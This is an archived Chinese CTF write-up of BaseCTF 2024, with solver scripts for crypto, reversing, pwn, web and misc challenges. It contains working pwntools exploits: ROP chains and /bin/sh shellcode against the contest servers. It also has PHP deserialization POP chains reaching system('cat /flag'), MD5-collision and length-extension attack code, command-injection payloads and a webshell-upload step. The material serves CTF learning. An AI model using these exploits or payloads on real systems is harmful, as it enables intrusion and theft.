---
title: Basectf2024
author: 0raN9e
blog_name: 0raN9e's Blog
blog_url: https://blog.0ran9e.cn/
source_url: https://blog.0ran9e.cn/posts/ctf/basectf2024
published_at: '2024-08-21'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- ctf
summary: BaseCTF 2024 个人题解
license: 版权归原作者所有
content_hash: sha256:14126f09027174cb253f3395cb2612c68c7cbb7e857cddf5d30db4b790334430
---

> **原文标题**：Basectf2024
> **作者 / 博客**：0raN9e（[0raN9e's Blog](https://blog.0ran9e.cn/)）
> **原文链接**：<https://blog.0ran9e.cn/posts/ctf/basectf2024>
> **发布日期**：2024-08-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Week1

## Crypto

### hello_crypto

```
from Crypto.Util.number import long_to_bytes
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

# 已知的 key1 和密文
key1 = 208797759953288399620324890930572736628
ciphertext = b'U\xcd\xf3\xb1 r\xa1\x8e\x88\x92Sf\x8a`Sk],\xa3(i\xcd\x11\xd0D\x1edd\x16[&\x92@^\xfc\xa9(\xee\xfd\xfb\x07\x7f:\x9b\x88\xfe{\xae'

# 将 key1 转换为字节格式
key = long_to_bytes(key1)

# 创建 AES 解密器
my_aes = AES.new(key=key, mode=AES.MODE_ECB)

# 解密并去除填充
decrypted_data = unpad(my_aes.decrypt(ciphertext), AES.block_size)

# 打印解密后的数据
print(decrypted_data)
```

### ez_rsa

```python
from Crypto.Util.number import long_to_bytes, inverse
import gmpy2

# 已知的 n, not_phi 和 c
n = 96557532552764825748472768984579682122986562613246880628804186193992067825769559200526147636851266716823209928173635593695093547063827866240583007222790344897976690691139671461342896437428086142262969360560293350630096355947291129943172939923835317907954465556018515239228081131167407674558849860647237317421
not_phi = 96557532552764825748472768984579682122986562613246880628804186193992067825769559200526147636851266716823209928173635593695093547063827866240583007222790384900615665394180812810697286554008262030049280213663390855887077502992804805794388166197820395507600028816810471093163466639673142482751115353389655533205
c = 37077223015399348092851894372646658604740267343644217689655405286963638119001805842457783136228509659145024536105346167019011411567936952592106648947994192469223516127472421779354488529147931251709280386948262922098480060585438392212246591935850115718989480740299246709231437138646467532794139869741318202945
e = 65537

# Step 1: 从 n 和 not_phi 计算出 p 和 q
# p*q = n, (p+2)*(q+2) = not_phi
# 展开得到 pq + 2p + 2q + 4 = not_phi
# p + q = (not_phi - n - 4) / 2

s = (not_phi - n - 4) // 2
# 使用求解二次方程的方法解出 p 和 q
# x^2 - sx + n = 0
discriminant = gmpy2.isqrt(s*s - 4*n)
p = (s + discriminant) // 2
q = (s - discriminant) // 2

# Step 2: 计算 φ(n)
phi = (p - 1) * (q - 1)

# Step 3: 计算私钥 d
d = inverse(e, phi)

# Step 4: 解密密文
m = pow(c, d, n)

# Step 5: 将解密的数字转换为字符串
decrypted_message = long_to_bytes(m)

# 打印解密后的数据
print(decrypted_message)
```

### 你会算md5吗

```python
import hashlib

# Helper function to compute MD5 hash of a string
def md5_hash(text):
    return hashlib.md5(text.encode()).hexdigest()

# Possible characters
possible_chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()_+-=[]{}|;:,.<>?/"

# Given hashes
hashes = [
    '9d5ed678fe57bcca610140957afab571', '0cc175b9c0f1b6a831c399e269772661',
    '03c7c0ace395d80182db07ae2c30f034', 'e1671797c52e15f763380b45e841ec32',
    '0d61f8370cad1d412f80b84d143e1257', 'b9ece18c950afbfa6b0fdbfa4ff731d3',
    '800618943025315f869e4e1f09471012', 'f95b70fdc3088560732a5ac135644506',
    '0cc175b9c0f1b6a831c399e269772661', 'a87ff679a2f3e71d9181a67b7542122c',
    '92eb5ffee6ae2fec3ad71c777531578f', '8fa14cdd754f91cc6554c9e71929cce7',
    'a87ff679a2f3e71d9181a67b7542122c', 'eccbc87e4b5ce2fe28308fd9f2a7baf3',
    '0cc175b9c0f1b6a831c399e269772661', 'e4da3b7fbbce2345d7772b0674a318d5',
    '336d5ebc5436534e61d16e63ddfca327', 'eccbc87e4b5ce2fe28308fd9f2a7baf3',
    '8fa14cdd754f91cc6554c9e71929cce7', '8fa14cdd754f91cc6554c9e71929cce7',
    '45c48cce2e2d7fbdea1afc51c7c6ad26', '336d5ebc5436534e61d16e63ddfca327',
    'a87ff679a2f3e71d9181a67b7542122c', '8f14e45fceea167a5a36dedd4bea2543',
    '1679091c5a880faf6fb5e6087eb1b2dc', 'a87ff679a2f3e71d9181a67b7542122c',
    '336d5ebc5436534e61d16e63ddfca327', '92eb5ffee6ae2fec3ad71c777531578f',
    '8277e0910d750195b448797616e091ad', '0cc175b9c0f1b6a831c399e269772661',
    'c81e728d9d4c2f636f067f89cc14862c', '336d5ebc5436534e61d16e63ddfca327',
    '0cc175b9c0f1b6a831c399e269772661', '8fa14cdd754f91cc6554c9e71929cce7',
    'c9f0f895fb98ab9159f51fd0297e236d', 'e1671797c52e15f763380b45e841ec32',
    'e1671797c52e15f763380b45e841ec32', 'a87ff679a2f3e71d9181a67b7542122c',
    '8277e0910d750195b448797616e091ad', '92eb5ffee6ae2fec3ad71c777531578f',
    '45c48cce2e2d7fbdea1afc51c7c6ad26', '0cc175b9c0f1b6a831c399e269772661',
    'c9f0f895fb98ab9159f51fd0297e236d', '0cc175b9c0f1b6a831c399e269772661',
    'cbb184dd8e05c9709e5dcaedaa0495cf'
]

# Find corresponding characters
decoded_flag = ''
for hash_val in hashes:
    found = False
    for char in possible_chars:
        if md5_hash(char) == hash_val:
            decoded_flag += char
            found = True
            break
    if not found:
        decoded_flag += '?'  # Use a placeholder if hash not found

print(f"Decoded flag: {decoded_flag}")
```

### 十七倍

```c
#include <stdio.h>

int main() {
    unsigned char cipher[] = {
        98, 113, 163, 181, 115, 148, 166, 43, 9, 95,
        165, 146, 79, 115, 146, 233, 112, 180, 48, 79,
        65, 181, 113, 146, 46, 249, 78, 183, 79, 133,
        180, 113, 146, 148, 163, 79, 78, 48, 231, 77
    };

    unsigned char flag[40];
    unsigned char inverse = 241;  // 17's modular inverse modulo 256

    for (int i = 0; i < 40; i++) {
        flag[i] = (cipher[i] * inverse) % 256;
    }

    // Print the decrypted flag
    printf("Decrypted flag: ");
    for (int i = 0; i < 40; i++) {
        printf("%c", flag[i]);
    }
    printf("\n");

    return 0;
}
```

### babypack

```python
from Crypto.Util.number import long_to_bytes

# 从文件中读取a和c的值
with open('D:\\谷歌\\babypack\\output.txt', 'r') as f:
    lines = f.readlines()
    a = eval(lines[0].strip().split('=')[1])
    c = int(lines[1].strip().split('=')[1])

bin_m = []
for i in range(len(a)):
    if c >= a[i]:
        bin_m.append('1')
        c -= a[i]
    else:
        bin_m.append('0')

# 将bin_m转换回整数m
m = int(''.join(bin_m), 2)

# 将m转换回flag
flag = long_to_bytes(m)
print(flag)
```

## Re

### You are good at IDA

按照shift和f12进行查找最后拼接就行了

**BaseCTF{Y0u_4Re_900d_47_id4}**

### UPX mini

QmFzZUNURntIYXYzX0BfZzBvZF90MW0zISEhfQ==

base64解密

**BaseCTF{Hav3_@_g0od_t1m3!!!}**

### ez_maze

```python
from collections import deque

def find_path(maze, start_pos, end_pos):
    ROWS = len(maze)
    COLS = len(maze[0])

    def move(pos, direction):
        x, y = divmod(pos, COLS)
        if direction == 'd':  # Right
            return pos + 1
        elif direction == 's':  # Down
            return pos + COLS
        elif direction == 'w':  # Up
            return pos - COLS
        elif direction == 'a':  # Left
            return pos - 1
        return pos

    def is_valid(pos):
        if pos < 0 or pos >= ROWS * COLS:
            return False
        x, y = divmod(pos, COLS)
        return maze[x][y] != '$'

    queue = deque([(start_pos, '')])
    visited = set()
    visited.add(start_pos)

    while queue:
        current_pos, path = queue.popleft()
        if current_pos == end_pos:
            return path

        for direction in 'dsaw':
            new_pos = move(current_pos, direction)
            if is_valid(new_pos) and new_pos not in visited:
                visited.add(new_pos)
                queue.append((new_pos, path + direction))

    return None

# 迷宫初始化
maze = [
    "x$$$$$$$$$$$$$$",
    "&&&&&&$$$$$$$$$",
    "&$&$$&$$&&&&&$$",
    "&$&$$$&&$$$$&$$",
    "&$$$&&&$$$$$&$$",
    "&$$$&$&&$&$$$$$",
    "&$$$&$&$$&&&$$$",
    "&&&&&$&&&&$&$$$",
    "$$$$$$&&&&&&$$$",
    "$$$$$$&$$$$$$$$",
    "$$$&&&&$$&&&$$$",
    "$$$&&&&&&&$$$$$",
    "$$$$$$$$$&$$&$$",
    "$$$$$$$$$&$&$$$",
    "$$$$$$&&&&&&&&y"
]

# 将迷宫数据转换为一维列表
ROWS = 15
COLS = 15
maze_1d = ''.join(maze)

# 起点和终点
START = 0
END = (ROWS - 1) * COLS + (COLS - 1)  # 最后一行最后一列的位置

# 查找路径
path = find_path([maze_1d[i * COLS:(i + 1) * COLS] for i in range(ROWS)], START, END)
if path:
    print(f"找到的路径：{path}")
else:
    print("没有找到路径")
```

最后进行MD5加密就行

### BasePlus

```python
import base64

# Secret array used in encoding
Secret = '/128GhIoPQROSTeUbADfgHijKLM+n0pFWXY456xyzB7=39VaqrstJklmNuZvwcdEC'

def decode(encoded_str):
    decoded_str = ""

    # Step 1: XOR each character with 0xE to undo the XOR applied during encoding
    xor_str = "".join(chr(ord(char) ^ 0xE) for char in encoded_str)

    # Process the string in chunks of 4 characters
    for i in range(0, len(xor_str), 4):
        enc_chunk = xor_str[i:i+4]

        try:
            # Reverse the Base64-like encoding using the Secret array
            v15 = (Secret.index(enc_chunk[0]) << 2) | (Secret.index(enc_chunk[1]) >> 4)
            v16 = ((Secret.index(enc_chunk[1]) & 0xF) << 4) | (Secret.index(enc_chunk[2]) >> 2)
            v17 = ((Secret.index(enc_chunk[2]) & 0x3) << 6) | Secret.index(enc_chunk[3])

            # Reconstruct the original characters
            decoded_str += chr(v15)
            if v16 != 0:
                decoded_str += chr(v16)
            if v17 != 0:
                decoded_str += chr(v17)

        except ValueError as e:
            print(f"Error processing chunk: {enc_chunk} - {e}")
            return None

    return decoded_str

# Example usage
encoded_str = "lvfzBiZiOw7<lhF8dDOfEbmI]i@bdcZfEc^z>aD!"
decoded_str = decode(encoded_str)

if decoded_str is not None:
    print(f"Decoded string: {decoded_str}")
else:
    print("Decoding failed due to an error.")
```

### Ez Xor

```python
import struct

def key_stream(key, length):
    """生成与输入数据长度相同的key stream"""
    return bytes([i ^ key[i % len(key)] for i in range(length)])

def encrypt_decrypt(data, key_stream):
    """对数据进行加密/解密操作"""
    return bytes([data[i] ^ key_stream[len(data) - i - 1] for i in range(len(data))])

def attempt_decryption(encrypted_data, key):
    """尝试用给定的key解密数据"""
    key_stream_data = key_stream(key, len(encrypted_data))
    decrypted = encrypt_decrypt(encrypted_data, key_stream_data)

    try:
        flag = decrypted.decode('ascii')
        if flag.startswith("Base"):
            return flag, "可能的flag"
        else:
            return flag, "解密结果"
    except UnicodeDecodeError:
        return decrypted.hex(), "无法解码为ASCII，十六进制结果"

def main():
    encrypted_flag = (
        b'\x01\x09\x05\x25\x26\x2D\x0B\x1D'
        b'\x24\x7A\x31\x20\x1E\x49\x3D\x67'
        b'\x4D\x50\x08\x25\x2E\x6E\x05\x34'
        b'\x22\x40\x3B\x25'
    )

    key_value = 7499608

    # 定义不同格式的key
    keys = [
        struct.pack('<I', key_value),      # 小端 32 位
        struct.pack('>I', key_value),      # 大端 32 位
        struct.pack('<I', key_value)[:3],  # 小端 24 位
        struct.pack('>I', key_value)[1:],  # 大端 24 位
    ]

    for i, key in enumerate(keys):
        print(f"\n尝试 key {i + 1}: {key.hex()}")
        result, status = attempt_decryption(encrypted_flag, key)
        print(f"{status}: {result}")

if __name__ == "__main__":
    main()
```

## Pwn

### 签个到吧

```python
from pwn import *
# 设置连接信息
host = 'challenge.basectf.fun'
port = 33292
# 连接到远程服务
p = remote(host, port)

# 发送和接收数据
p.sendline(b'cat /flag')
response = p.recvline()
print(response.decode())

# 继续其他的交互操作
# 关闭连接
p.close()
```

### echo

```python
from pwn import *

# 设置连接信息
host = 'challenge.basectf.fun'
port = 40511

# 连接到远程服务
p = remote(host, port)

# 尝试使用 echo 和 bash 的 < 操作符读取文件
p.sendline(b'echo $(</flag)')
response = p.recvline()
print(response.decode())

# 关闭连接
p.close()
```

### 我把她丢了

填充使其溢出调用到bin/sh,就可以了

```python
from pwn import *

p = remote("challenge.basectf.fun", 49516)

#system_plt=elf.plt["system"]
pop_rdi_ret=0x0000000000401196
main=0x000000000040124B
payload=0x78*b'a'+p64(pop_rdi_ret)+p64(0x0000000000402008)+p64(0x000000000040120F)+p64(main)
#寄存器地址->bin/sh调用到system最后进入main
p.sendline(payload)

# 进入交互模式
p.interactive()
```

### Re2text

```python
from pwn import *

# 连接到远程服务
p = remote("challenge.basectf.fun", 30147)

# 构造 payload
payload = b'a' * 0x28+p64(0x40101A)+p64(0x4011a4)           # 填充缓冲区

# 发送 payload
p.sendline(payload)

# 进入交互模式
p.interactive()
```

### shellcode_level0

```python
from pwn import *

# 连接到远程服务
p = remote('challenge.basectf.fun', 49846)

# Shellcode 是一段二进制代码，可以直接在内存中执行。这个 shellcode 会启动一个 /bin/sh shell。

shellcode = (
    b"\x48\x31\xc0"            # xor rax, rax        ; 清空 rax 寄存器 (rax = 0)
    b"\x50"                    # push rax            ; 将 rax (0) 压入栈，作为 NULL 终止符
    b"\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68" # mov rbx, 0x68732f2f6e69622f ; 将 "/bin//sh" 存入 rbx
    b"\x53"                    # push rbx            ; 将 rbx ("/bin//sh") 压入栈
    b"\x48\x89\xe7"            # mov rdi, rsp        ; 将栈指针 rsp 的值赋给 rdi，现在 rdi 指向 "/bin//sh"
    b"\x48\x31\xf6"            # xor rsi, rsi        ; 清空 rsi 寄存器 (rsi = 0)，表示 NULL
    b"\x48\x31\xd2"            # xor rdx, rdx        ; 清空 rdx 寄存器 (rdx = 0)，表示 NULL
    b"\x48\x31\xc0"            # xor rax, rax        ; 清空 rax 寄存器 (rax = 0)
    b"\xb0\x3b"                # mov al, 0x3b        ; 将 0x3b (59) 赋给 al 寄存器，59 是 execve 的系统调用号
    b"\x0f\x05"                # syscall             ; 触发系统调用，执行 execve("/bin/sh", NULL, NULL)
)

p.sendline(shellcode)

p.interactive()
```

## web

### HTTP 是什么呀

?basectf=we1c%2500me

Base=fl@g

![http1](./images/01.webp)

![http2](./images/02.webp)

![http3](./images/03.webp)

base解密得到flag

### 喵喵喵´•ﻌ•`

![喵喵喵](./images/04.webp)

### md5绕过欸

![md5](./images/05.webp)

### A Dark Room

直接查看源码得到flag

### upload

上传一句话木马，观看源码在uploads/，直接上传php即可

### Aura 酱的礼物

混了个二血😋

前两个一个是php伪协议，一个直接输入

第三个

我是用的是@进行重定向，然后用我自己的vps开个端口进行拼接就行（理论上不需要这么复杂，只是最先想到这个办法

![aura](./images/06.webp)

最后进行伪协议读取flag

// flag{c985afc7-50f1-44e5-87f0-221d081b9459} Aura 酱有拿到一血吗？

## Misc

### 你也喜欢圣物吗

打开下来先用010打开图片看，底部有个base64的编码

提示去看LSB

利用stegsolve进行分析，得到key

解开第一层压缩包

第二层伪加密工具进行解密，打开进去滑到下面有个真的flag

### 根本进不去啊!

![进不去](./images/07.webp)

dig的命令是进行域信息搜索器，找txt得到flag

### 海上遇到了鲨鱼

利用wireshark打开，http找到php,里面有flag,进行简单的反转得到flag

### 正着看还是反着看呢？

利用python读取图片文件，然后反转图片进行逆向

将文件拖到虚拟机，进行foremost，里面有压缩包解压得到flag

### Base

直接64，32进行解密

### 签到！DK 盾！

直接公众号发送就行

### 人生苦短，我用Python

其他部分都可以看着推，我这边放一下**推算15**的情况

```python
import itertools

# 目标值
target_value = 41378751114180610

# 我们已知的 flag 结构
flag = 'BaseCTF{s1Mpl3_1s_l1Tt3r_Th4n_C0mPl3x}'

# 定义我们将尝试的字符集
charset = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_'

# 计算函数
def calculate_sum(chars):
    return sum(ord(c) * 2024_08_15 ** idx for idx, c in enumerate(chars))

# 生成所有可能的组合并测试
for combo in itertools.product(charset, repeat=3):
    candidate = ''.join(combo)
    if calculate_sum(candidate) == target_value:
        # 找到符合条件的组合，更新 flag
        flag = flag[:17] + candidate + flag[20:]
        print(f"Found correct sequence: {candidate}")
        print(f"Correct flag: {flag}")
        break
else:
    print("No valid sequence found.")
#得到flagimport itertools

# 目标值
target_value = 41378751114180610

# 我们已知的 flag 结构
flag = 'BaseCTF{s1Mpl3_1s_l1Tt3r_Th4n_C0mPl3x}'

# 定义我们将尝试的字符集
charset = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_'

# 计算函数
def calculate_sum(chars):
    return sum(ord(c) * 2024_08_15 ** idx for idx, c in enumerate(chars))

# 生成所有可能的组合并测试
for combo in itertools.product(charset, repeat=3):
    candidate = ''.join(combo)
    if calculate_sum(candidate) == target_value:
        # 找到符合条件的组合，更新 flag
        flag = flag[:17] + candidate + flag[20:]
        print(f"Found correct sequence: {candidate}")
        print(f"Correct flag: {flag}")
        break
else:
    print("No valid sequence found.")
#BaseCTF{s1Mpl3_1s_BeTt3r_Th4n_C0mPl3x}
```

### 倒计时？海报！

配合stegsolve即可正确食用，一开始一直没写听说废眼，真正做的话十分钟以内估计就解决了附上各个对应的截图

![haibao1](./images/08.png)

![haibao2](./images/09.webp)

![haibao3](./images/10.webp)

![haibao4](./images/11.webp)

![haibao1](./images/12.webp)

![haibao1](https://blog.0ran9e.cn/posts/ctf/basectf2024/.haibao6.png)

![haibao1](./images/13.webp)

![haibao1](./images/14.webp)

![haibao1](./images/15.webp)

![haibao10](./images/16.webp)

**BaseCTF{c0unt_d0wn_fro3_X_every_d@y_i5_re@11y_c0o1_@nd_h@rd_t0_do_1t_ev3ry_n1ght}**

### 喵喵太可爱了

跟着幸运儿拿的flag

**BaseCTF{m1a0_mi@o_1s_n0t_a_b3tr4yer_t0_t3l1_the_f1ag}**

# week2(以后只写web了，orz)

## web

### ez_ser

```php
<?php
highlight_file(__FILE__);
error_reporting(0);

class re{
    public $chu0;
    public function __toString(){
        if(!isset($this->chu0)){
            return "I can not believes!";
        }
        $this->chu0->$nononono;
    }
}

class web {
    public $kw;
    public $dt;

    public function __wakeup() {
        echo "lalalla".$this->kw;
    }

    public function __destruct() {
        echo "ALL Done!";
    }
}

class pwn {
    public $dusk;
    public $over;

    public function __get($name) {
        if($this->dusk != "gods"){
            echo "什么，你竟敢不认可?";
        }
        $this->over->getflag();
    }
}

class Misc {
    public $nothing;
    public $flag;

    public function getflag() {
        eval("system('cat /flag');");
    }
}

class Crypto {
    public function __wakeup() {
        echo "happy happy happy!";
    }

    public function getflag() {
        echo "you are over!";
    }
}
$ser = $_GET['ser'];
unserialize($ser);
?>
```

构造exp

```php
$exp = new web;
$exp->kw = new re;
$exp->kw->chu0 = new pwn;
$exp->kw->chu0->over = new Misc;
echo urlencode(serialize($exp));
```

### 一起吃豆豆

不能直接f12，可以用浏览器的开发者工具打开f12，看js代码

```js
context.fillText(_LIFE ? atob("QmFzZUNURntKNV9nYW0zXzFzX2Vhc3lfdDBfaDRjayEhfQ==") : 'GAME OVER', this.x, this.y);
```

base64解一下就出来了

### Happy Birthday

尝试了一下发现要传pdf格式并且需要文件相同，可以参考我php绕过那篇文章，利用fastcoll.exe生成两个文件，得到flag

### 你听不到我的声音

这题考察的是这个函数没有直接的回显，可以重定向，利用>得到flag

```bash
cmd=cat /flag>1.txt
```

### Really EZ POP

```php
<?php
highlight_file(__FILE__);

class Sink
{
    private $cmd = 'echo 123;';
    public function __toString()
    {
        eval($this->cmd);
    }
}

class Shark
{
    private $word = 'Hello, World!';
    public function __invoke()
    {
        echo 'Shark says:' . $this->word;
    }
}

class Sea
{
    public $animal;
    public function __get($name)
    {
        $sea_ani = $this->animal;
        echo 'In a deep deep sea, there is a ' . $sea_ani();
    }
}

class Nature
{
    public $sea;

    public function __destruct()
    {
        echo $this->sea->see;
    }
}

if ($_POST['nature']) {
    $nature = unserialize($_POST['nature']);
}
```

构造exp

```php
$exp = new Nature;
$exp->sea = new Sea;
$exp->sea->see = new Sink;
echo urlencode(serialize($exp));
```

### RCEisamazingwithspace

过滤了空格，用常见的空格绕过就行

网上搜搜就行了，没什么好说的

### 数学大师

本体唯一的写脚本难度就是代码逻辑问题，本人写错的原因就是因为post了两次导致一直重复发包始终分数为1，就直接上exp了

```python
import requests
import re
url = 'http://challenge.basectf.fun:29992/'
session = requests.Session()
session.cookies.set('PHPSESSID', '7ovv17kbkuh5f6pr1d2tbk07qt')
response = session.post(url)
math = re.search(r'second (\d+.+?)\?', response.text)
math = math.group(1).strip()
math = math.replace('÷', '//').replace('×', '*')
answer = eval(math)
for i in range(51):
    post_data = {'answer': answer}
    post_response = session.post(url, data=post_data)
    math = re.search(r'second (\d+.+?)\?', post_response.text)
    math = math.group(1).strip()
    math = math.replace('÷', '//').replace('×', '*')
    answer = eval(math)
    print(post_response.text)
```

### 所以你说你懂 MD5?

```php
<?php
session_start();
highlight_file(__FILE__);
// 所以你说你懂 MD5 了?

$apple = $_POST['apple'];
$banana = $_POST['banana'];
if (!($apple !== $banana && md5($apple) === md5($banana))) {
    die('加强难度就不会了?');
}

// 什么? 你绕过去了?
// 加大剂量!
// 我要让他成为 string
$apple = (string)$_POST['appple'];
$banana = (string)$_POST['bananana'];
if (!((string)$apple !== (string)$banana && md5((string)$apple) == md5((string)$banana))) {
    die('难吗?不难!');
}

// 你还是绕过去了?
// 哦哦哦, 我少了一个等于号
$apple = (string)$_POST['apppple'];
$banana = (string)$_POST['banananana'];
if (!((string)$apple !== (string)$banana && md5((string)$apple) === md5((string)$banana))) {
    die('嘻嘻, 不会了? 没看直播回放?');
}

// 你以为这就结束了
if (!isset($_SESSION['random'])) {
    $_SESSION['random'] = bin2hex(random_bytes(16)) . bin2hex(random_bytes(16)) . bin2hex(random_bytes(16));
}

// 你想看到 random 的值吗?
// 你不是很懂 MD5 吗? 那我就告诉你他的 MD5 吧
$random = $_SESSION['random'];
echo md5($random);
echo '<br />';

$name = $_POST['name'] ?? 'user';

// check if name ends with 'admin'
if (substr($name, -5) !== 'admin') {
    die('不是管理员也来凑热闹?');
}

$md5 = $_POST['md5'];
if (md5($random . $name) !== $md5) {
    die('伪造? NO NO NO!');
}

// 认输了, 看样子你真的很懂 MD5
// 那 flag 就给你吧
echo "看样子你真的很懂 MD5";
echo file_get_contents('/flag');
```

第一层正常的数组绕过

```bash
apple[]=1&banana[]=2
```

第二层和第三层都强制转string了，可以利用到fastcoll来获得内容进行绕过，这里我直接用网上的了

```bash
appple=psycho%0A%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00W%ADZ%AF%3C%8A%13V%B5%96%18m%A5%EA2%81_%FB%D9%24%22%2F%8F%D4D%A27vX%B8%08%D7m%2C%E0%D4LR%D7%FBo%10t%19%02%82%7D%7B%2B%9Bt%05%FFl%AE%8DE%F4%1F%84%3C%AE%01%0F%9B%12%D4%81%A5J%F9H%0FyE%2A%DC%2B%B1%B4%0F%DEcC%40%DA29%8B%C3%00%7F%8B_h%C6%D3%8Bd8%AF%85%7C%14w%06%C2%3AC%BC%0C%1B%FD%BB%98%CE%16%CE%B7%B6%3A%F3%99%B59%F9%FF%C2&bananana=psycho%0A%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00W%ADZ%AF%3C%8A%13V%B5%96%18m%A5%EA2%81_%FB%D9%A4%22%2F%8F%D4D%A27vX%B8%08%D7m%2C%E0%D4LR%D7%FBo%10t%19%02%02%7E%7B%2B%9Bt%05%FFl%AE%8DE%F4%1F%04%3C%AE%01%0F%9B%12%D4%81%A5J%F9H%0FyE%2A%DC%2B%B1%B4%0F%DEc%C3%40%DA29%8B%C3%00%7F%8B_h%C6%D3%8Bd8%AF%85%7C%14w%06%C2%3AC%3C%0C%1B%FD%BB%98%CE%16%CE%B7%B6%3A%F3%9959%F9%FF%C2&apppple=psycho%0A%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00W%ADZ%AF%3C%8A%13V%B5%96%18m%A5%EA2%81_%FB%D9%24%22%2F%8F%D4D%A27vX%B8%08%D7m%2C%E0%D4LR%D7%FBo%10t%19%02%82%7D%7B%2B%9Bt%05%FFl%AE%8DE%F4%1F%84%3C%AE%01%0F%9B%12%D4%81%A5J%F9H%0FyE%2A%DC%2B%B1%B4%0F%DEcC%40%DA29%8B%C3%00%7F%8B_h%C6%D3%8Bd8%AF%85%7C%14w%06%C2%3AC%BC%0C%1B%FD%BB%98%CE%16%CE%B7%B6%3A%F3%99%B59%F9%FF%C2&banananana=psycho%0A%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00W%ADZ%AF%3C%8A%13V%B5%96%18m%A5%EA2%81_%FB%D9%A4%22%2F%8F%D4D%A27vX%B8%08%D7m%2C%E0%D4LR%D7%FBo%10t%19%02%02%7E%7B%2B%9Bt%05%FFl%AE%8DE%F4%1F%04%3C%AE%01%0F%9B%12%D4%81%A5J%F9H%0FyE%2A%DC%2B%B1%B4%0F%DEc%C3%40%DA29%8B%C3%00%7F%8B_h%C6%D3%8Bd8%AF%85%7C%14w%06%C2%3AC%3C%0C%1B%FD%BB%98%CE%16%CE%B7%B6%3A%F3%9959%F9%FF%C2
```

最后一层已知$random的MD5值，可以控制name和md5的值，求等式进行绕过，通过了解知道是MD5长度拓展攻击

先前一直在找hashpump的一直不好用现在贴一个比较好用的脚本

```python
from struct import pack, unpack
from math import floor, sin

"""
MD5 Extension Attack
====================

@refs
https://github.com/shellfeel/hash-ext-attack
"""

class MD5:

    def __init__(self):
        self.A, self.B, self.C, self.D = \
            (0x67452301, 0xefcdab89, 0x98badcfe, 0x10325476)  # initial values
        self.r: list[int] = \
            [7, 12, 17, 22] * 4 + [5,  9, 14, 20] * 4 + \
            [4, 11, 16, 23] * 4 + [6, 10, 15, 21] * 4  # shift values
        self.k: list[int] = \
            [floor(abs(sin(i + 1)) * pow(2, 32))
             for i in range(64)]  # constants

    def _lrot(self, x: int, n: int) -> int:
        # left rotate
        return (x << n) | (x >> 32 - n)

    def update(self, chunk: bytes) -> None:
        # update the hash for a chunk of data (64 bytes)
        w = list(unpack('<'+'I'*16, chunk))
        a, b, c, d = self.A, self.B, self.C, self.D

        for i in range(64):
            if i < 16:
                f = (b & c) | ((~b) & d)
                flag = i
            elif i < 32:
                f = (b & d) | (c & (~d))
                flag = (5 * i + 1) % 16
            elif i < 48:
                f = (b ^ c ^ d)
                flag = (3 * i + 5) % 16
            else:
                f = c ^ (b | (~d))
                flag = (7 * i) % 16

            tmp = b + \
                self._lrot((a + f + self.k[i] + w[flag])
                           & 0xffffffff, self.r[i])
            a, b, c, d = d, tmp & 0xffffffff, b, c

        self.A = (self.A + a) & 0xffffffff
        self.B = (self.B + b) & 0xffffffff
        self.C = (self.C + c) & 0xffffffff
        self.D = (self.D + d) & 0xffffffff

    def extend(self, msg: bytes) -> None:
        # extend the hash with a new message (padded)
        assert len(msg) % 64 == 0
        for i in range(0, len(msg), 64):
            self.update(msg[i:i + 64])

    def padding(self, msg: bytes) -> bytes:
        # pad the message
        length = pack('<Q', len(msg) * 8)

        msg += b'\x80'
        msg += b'\x00' * ((56 - len(msg)) % 64)
        msg += length

        return msg

    def digest(self) -> bytes:
        # return the hash
        return pack('<IIII', self.A, self.B, self.C, self.D)

def verify_md5(test_string: bytes) -> None:
    # (DEBUG function) verify the MD5 implementation
    from hashlib import md5 as md5_hashlib

    def md5_manual(msg: bytes) -> bytes:
        md5 = MD5()
        md5.extend(md5.padding(msg))
        return md5.digest()

    manual_result = md5_manual(test_string).hex()
    hashlib_result = md5_hashlib(test_string).hexdigest()

    assert manual_result == hashlib_result, "Test failed!"

def attack(message_len: int, known_hash: str,
           append_str: bytes) -> tuple:
    # MD5 extension attack
    md5 = MD5()

    previous_text = md5.padding(b"*" * message_len)
    current_text = previous_text + append_str

    md5.A, md5.B, md5.C, md5.D = unpack("<IIII", bytes.fromhex(known_hash))
    md5.extend(md5.padding(current_text)[len(previous_text):])

    return current_text[message_len:], md5.digest().hex()

if __name__ == '__main__':

    message_len = int(input("[>] Input known text length: "))
    known_hash = input("[>] Input known hash: ").strip()
    append_text = input("[>] Input append text: ").strip().encode()

    print("[*] Attacking...")

    extend_str, final_hash = attack(message_len, known_hash, append_text)

    from urllib.parse import quote
    from base64 import b64encode

    print("[+] Extend text:", extend_str)
    print("[+] Extend text (URL encoded):", quote(extend_str))
    print("[+] Extend text (Base64):", b64encode(extend_str).decode())
    print("[+] Final hash:", final_hash)
```

通过对源码的分析得知random的长度应该是96

![dongmd5](./images/17.webp)

然后填入就好了

![dongmd51](./images/18.webp)

# week3

## web

### ez_php_jail

